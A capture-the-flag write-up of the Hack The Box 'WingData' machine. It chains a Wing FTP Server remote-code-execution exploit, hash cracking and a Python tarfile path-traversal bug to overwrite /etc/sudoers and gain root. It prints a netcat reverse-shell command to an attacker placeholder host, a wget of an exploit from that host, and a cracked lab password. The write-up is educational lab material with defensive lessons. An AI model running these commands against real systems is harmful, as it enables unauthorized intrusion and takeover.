# Hack The Box — WingData
![](images/1.png)
**Platform:** Hack The Box  
**Season:** 10  
**Difficulty:** Easy  
**Author:** WackyH4cker  
**Operating System:** Linux

## Overview

WingData is an Easy-rated Linux machine on Hack The Box. The initial foothold comes from an unauthenticated remote code execution vulnerability in Wing FTP Server. After gaining access, credentials stored in the server's configuration files can be extracted and cracked to obtain an SSH session as another user.

For privilege escalation, a vulnerable Python `tarfile` extraction process can be abused to write outside its intended directory and modify `/etc/sudoers`.

## Attack Path

```text
Reconnaissance
      |
      v
Discover HTTP and SSH services
      |
      v
Virtual host enumeration
      |
      v
Wing FTP Server v7.4.3
      |
      v
CVE-2025-47812 — Unauthenticated RCE
      |
      v
Shell as wingftp
      |
      v
Extract wacky.xml and crack password hash
      |
      v
SSH access as wacky
      |
      v
sudo permissions enumeration
      |
      v
CVE-2025-4517 — Python tarfile vulnerability
      |
      v
Modify /etc/sudoers
      |
      v
Root access
```

## 1. Reconnaissance

### Configure `/etc/hosts`

First, map the target IP address to its hostname. This allows us to use the domain name during enumeration.

Attacker machine:

```bash
iamwhoiam@stp369:~$ echo "<TARGET_IP> wingdata.htb" | sudo tee -a /etc/hosts
```

### Port Scanning

I started with a full TCP port scan to identify exposed services.

**Phase 1 — Discover open ports**

```bash
iamwhoiam@stp369:~$ sudo nmap -p- --open -Pn --min-rate 5000 -oA ports -vvv wingdata.htb
```

**Phase 2 — Service and version detection**

Extract the discovered ports from the grepable output:

```bash
iamwhoiam@stp369:~$ grep -oP '\d+/open' ports.gnmap | cut -d'/' -f1 | sort -u | tr '\n' ',' | sed 's/,$//' > ports.txt
```

Run the default scripts and version detection against those ports:

```bash
iamwhoiam@stp369:~$ sudo nmap -sCV -p$(cat ports.txt) -Pn -oA scan -vvv wingdata.htb
```

The scan identified these services:

| Port | Service | Version / Information |
|---|---|---|
| 22 | SSH | OpenSSH 9.2p1 (Debian 12) |
| 80 | HTTP | Apache httpd 2.4.66 (Debian) |

### Web Enumeration

I checked the website for commonly exposed directories using FFUF.

```bash
iamwhoiam@stp369:~$ ffuf -u http://wingdata.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403 -t 40
```

Some of the discovered paths were:

```text
/assets     [Status: 301]
/vendor     [Status: 301]
```

These results did not reveal an obvious entry point, so I moved on to virtual host enumeration.

```bash
iamwhoiam@stp369:~$ ffuf -ic -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u "http://wingdata.htb" -H "Host: FUZZ.wingdata.htb" -fw 21
```

The scan returned:

```text
ftp    [Status: 200, Size: 678]
```

This revealed another virtual host: `ftp.wingdata.htb`.

Add the new hostname to `/etc/hosts`:

```bash
iamwhoiam@stp369:~$ sudo sed -i 's/wingdata.htb/wingdata.htb ftp.wingdata.htb/' /etc/hosts
```

Opening `http://ftp.wingdata.htb` revealed a Wing FTP Server login page. The server was running version **7.4.3**.

## 2. Initial Foothold — CVE-2025-47812

### Vulnerability Explanation

CVE-2025-47812 affects Wing FTP Server and allows unauthenticated attackers to execute commands remotely. The vulnerable request handling allows commands to be processed without correctly validating the user's session.

Since the discovered server was running a vulnerable version, I investigated this vulnerability for initial access.

### Prepare the Exploit

Download the public proof of concept:

```bash
iamwhoiam@stp369:~$ git clone https://github.com/4m3rr0r/CVE-2025-47812-poc.git
iamwhoiam@stp369:~$ cd CVE-2025-47812-poc
```

Start a listener on the attacker machine:

```bash
iamwhoiam@stp369:~$ penelope -p 8443
```

Execute the exploit and provide a reverse shell command:

```bash
iamwhoiam@stp369:~/CVE-2025-47812-poc$ python CVE-2025-47812.py -u http://ftp.wingdata.htb -c "nc <ATTACKER_IP> 8443 -e /bin/sh" -v
```

The exploit output showed that the request was sent to the target and a UID was extracted:

```text
[*] Testing target: http://ftp.wingdata.htb
[+] Sending POST request to http://ftp.wingdata.htb/loginok.html with command: 'nc <ATTACKER_IP> 8443 -e /bin/sh' and username: 'anonymous'
[+] UID extracted: [UID_VALUE]
[+] Sending GET request to http://ftp.wingdata.htb/dir.html with UID: [UID_VALUE]
```

### Verify the Shell

The reverse connection arrived at the listener. I checked the current account and hostname:

```bash
wingftp@wingdata:/opt/wftpserver$ id
uid=1000(wingftp) gid=1000(wingftp) groups=1000(wingftp),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev)

wingftp@wingdata:/opt/wftpserver$ hostname
wingdata
```

Initial access was successful, and the shell was running as `wingftp`.

## 3. Credential Discovery

After obtaining the shell, I looked for XML files inside the Wing FTP Server installation directory. These files can contain account configuration details.

```bash
wingftp@wingdata:/opt/wftpserver$ find /opt/wftpserver -name "*.xml" 2>/dev/null
```

The search identified:

```text
/opt/wftpserver/Data/1/users/wacky.xml
```

Read the file:

```bash
wingftp@wingdata:/opt/wftpserver$ cat /opt/wftpserver/Data/1/users/wacky.xml
```

The relevant entry contained a username and password hash:

```xml
<User>
  ...
  <Username>wacky</Username>
  <Password>32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca</Password>
  ...
</User>
```

The stored value was a salted SHA-256 hash. In this case, the salt was `WingFTP`, and the hash format was compatible with Hashcat mode `1410`.

### Crack the Hash

On the attacker machine, create a file containing the hash and salt:

```bash
iamwhoiam@stp369:~$ echo "32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca:WingFTP" > hash.txt
```

Run Hashcat using the appropriate mode:

```bash
iamwhoiam@stp369:~$ hashcat -m 1410 hash.txt /usr/share/wordlists/rockyou.txt
```

Hashcat successfully recovered the password:

```text
32940defd3c3ef70a2dd44a5301ff984c4742f0baae76ff5b8783994f8a503ca:WingFTP:!#7Blushing^*Bride5

Session..........: hashcat
Status...........: Cracked
```

The recovered credentials were:

| Username | Password |
|---|---|
| `wacky` | `!#7Blushing^*Bride5` |

## 4. Lateral Movement — SSH as wacky

With valid credentials available, I tested whether the same password could be used for SSH access.

From the attacker machine:

```bash
iamwhoiam@stp369:~$ ssh wacky@wingdata.htb
```

Enter the recovered password when prompted.

After logging in, I checked the user's home directory for the user flag:

```bash
wacky@wingdata:~$ cat ~/user.txt
```

The user flag was obtained.

## 5. Privilege Escalation — CVE-2025-4517

### Inspect sudo Permissions

The next step was to determine which commands the current user could execute with elevated privileges.

```bash
wacky@wingdata:~$ sudo -l
```

The output showed:

```text
Matching Defaults entries for wacky on wingdata:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User wacky may run the following commands on wingdata:
    (root) NOPASSWD: /usr/local/bin/python3 /opt/backup_clients/restore_backup_clients.py *
```

The important finding was that `wacky` could execute the Python backup restoration script as root without entering a password.

I inspected the script:

```bash
wacky@wingdata:~$ cat /opt/backup_clients/restore_backup_clients.py
```

The script restores client backup archives from:

```text
/opt/backup_clients/backups/
```

It uses Python's `tarfile` module to extract the archive contents with `extractall()` and the `filter="data"` option.

This extraction behavior became the focus of the privilege escalation.

### Understanding CVE-2025-4517

CVE-2025-4517 is a vulnerability in Python's `tarfile` extraction handling. Under affected conditions, a specially crafted TAR archive can write files outside its intended extraction directory, even when the `data` extraction filter is used.

The exploit technique involves combining several archive features:

1. **Deeply nested paths:** Constructs directory paths that exceed normal path-length limits.
2. **Symbolic links:** Uses symlinks to redirect extraction outside the intended directory.
3. **Hard links:** Uses hard-link entries to reach files through the escaped paths.

By abusing this behavior, the exploit can write to a sensitive system file. In this machine, the target was `/etc/sudoers`.

## 6. Exploiting the Backup Extraction Process

The provided proof of concept automates the creation and deployment of a malicious TAR archive. It then invokes the vulnerable backup restoration process.

### Download the Exploit

On the attacker machine:

```bash
iamwhoiam@stp369:~$ git clone https://github.com/AzureADTrent/CVE-2025-4517-POC-HTB-WingData
```

Copy the exploit into the directory that will be served over HTTP:

```bash
iamwhoiam@stp369:~$ cp CVE-2025-4517-POC-HTB-WingData/CVE-2025-4517-POC.py ~/http/exploit.py
```

Start a simple HTTP server using `goshs`:

```bash
iamwhoiam@stp369:~$ goshs -d ~/http -p 80 -i 0.0.0.0
```

### Transfer and Execute the Exploit

From the target's `wacky` SSH session, download the script:

```bash
wacky@wingdata:~$ wget http://<ATTACKER_IP>/exploit.py
```

Execute it:

```bash
wacky@wingdata:~$ python3 exploit.py
```

### Exploit Execution

The proof of concept creates the malicious archive, places it in the backup directory, and triggers the vulnerable extraction script.

The important stages shown in the output were:

```text
[*] Target user: wacky
[*] Creating exploit tar for user: wacky
[*] Phase 1: Building nested directory structure...
[*] Phase 2: Creating symlink chain for path traversal...
[*] Phase 3: Creating escape symlink to /etc...
[*] Phase 4: Creating hardlink to /etc/sudoers...
[*] Phase 5: Writing sudoers entry...
[+] Exploit tar created: /tmp/cve_2025_4517_exploit.tar

[*] Deploying exploit to: /opt/backup_clients/backups/backup_9999.tar
[+] Exploit deployed successfully

[*] Triggering extraction via vulnerable script...
[+] Backup: backup_9999.tar
[+] Staging directory: /opt/backup_clients/restored_backups/restore_pwn_9999
[+] Extraction completed in /opt/backup_clients/restored_backups/restore_pwn_9999

[+] Extraction completed
[*] Verifying exploit success...
[+] SUCCESS! User 'wacky' added to sudoers
[+] Entry: wacky ALL=(ALL) NOPASSWD: ALL
```

The exploit successfully added the following entry to `/etc/sudoers`:

```text
wacky ALL=(ALL) NOPASSWD: ALL
```

This gave `wacky` unrestricted sudo privileges.

### Obtain Root Access

The exploit offered to start a root shell. After confirming, the session changed to root.

Alternatively, from the `wacky` shell, run:

```bash
wacky@wingdata:~$ sudo /bin/bash
```

Verify the current identity:

```bash
root@wingdata:/home/wacky# id
```

The shell now has root privileges.

## 7. Retrieve the Root Flag

Read the root flag:

```bash
root@wingdata:/home/wacky# cat /root/root.txt
```

Root access was successfully obtained, completing the machine.

![](images/2.png)
## 8. Attack Summary

| # | Stage | Technique / Tool | Result |
|---|---|---|---|
| 1 | Reconnaissance | Nmap | Identified SSH and HTTP |
| 2 | Web enumeration | FFUF | Discovered `ftp.wingdata.htb` |
| 3 | Initial access | CVE-2025-47812 | Remote shell as `wingftp` |
| 4 | Credential discovery | XML configuration inspection | Retrieved `wacky` password hash |
| 5 | Password cracking | Hashcat mode 1410 | Recovered the plaintext password |
| 6 | Lateral movement | SSH | Logged in as `wacky` and obtained user flag |
| 7 | Privilege enumeration | `sudo -l` | Found root-executable backup script |
| 8 | Privilege escalation | CVE-2025-4517 | Modified `/etc/sudoers` |
| 9 | Root access | `sudo /bin/bash` | Obtained root shell and root flag |

## Conclusion

WingData demonstrates how multiple weaknesses can be chained to compromise a Linux host. An unauthenticated vulnerability in Wing FTP Server provided the initial foothold. Sensitive credentials stored in application configuration files enabled lateral movement to another account. Finally, an unsafe backup extraction process involving Python's `tarfile` module allowed modification of `/etc/sudoers` and escalation to root.

**Key lessons:**

- Keep internet-facing services updated and restrict access to administrative interfaces.
- Avoid storing reusable credentials or sensitive authentication data in readable configuration files.
- Use unique passwords for different services and accounts.
- Review scripts permitted through `sudo`, especially those that process user-controlled files.
- Validate archive extraction paths and use secure extraction methods.
- Avoid granting unrestricted `NOPASSWD` permissions to scripts that process untrusted input.

**Disclaimer:** This write-up is intended for educational purposes and authorized lab environments such as Hack The Box. Do not test these techniques against systems without explicit permission.
